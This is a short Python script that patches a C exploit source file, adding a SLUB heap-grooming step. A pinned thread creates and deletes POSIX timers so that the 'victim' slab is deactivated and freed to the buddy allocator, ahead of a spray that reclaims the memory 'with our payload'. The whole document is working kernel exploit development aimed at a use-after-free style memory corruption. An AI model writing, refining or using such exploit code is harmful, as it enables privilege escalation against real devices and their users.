p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

# --- helper: deactivate the victim's slab so SLUB will discard it ----------
s = s.replace("""static void churn_timers(int n)""",
"""/* The victim's slab is CPU 5's *active* slab when it becomes empty, and SLUB
 * never discards an active slab -- it just keeps it around.  Filling it and then
 * pushing past it makes SLUB deactivate it (it goes to the full list), so the
 * subsequent free empties a non-active slab, which __slab_free() hands straight
 * to the buddy allocator (nr_partial is far above min_partial by then). */
static void *refill_free_thread(void *arg)
{
    static timer_t tmp[4 * TIMER_OBJS_PER_SLAB];
    struct sigevent ev;
    int n = (int)(long)arg;
    int i;

    pin_cpu(5);
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (i = 0; i < n; i++)
        if (timer_create(CLOCK_MONOTONIC, &ev, &tmp[i]) != 0)
            break;
    for (int j = 0; j < i; j++)
        timer_delete(tmp[j]);
    return NULL;
}

static void refill_free_on_cpu5(int n)
{
    pthread_t th;
    if (n > 4 * TIMER_OBJS_PER_SLAB)
        n = 4 * TIMER_OBJS_PER_SLAB;
    if (pthread_create(&th, NULL, refill_free_thread, (void *)(long)n) == 0)
        pthread_join(th, NULL);
}

static void churn_timers(int n)""")

# --- run_round: drain -> refill/free -> churn -> spray ---------------------
s = s.replace("""    free_prefill();
    if (g_verbose)
        dump_slab("after-drain");

    /* 3. reclaim it with our payload */""",
"""    free_prefill();
    if (g_verbose)
        dump_slab("after-drain");

    /* 3. deactivate the victim slab so the empty slab is actually discarded */
    refill_free_on_cpu5(3 * TIMER_OBJS_PER_SLAB);
    churn_timers(CHURN);
    if (g_verbose)
        dump_slab("after-refill");

    /* 4. reclaim it with our payload */""")

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
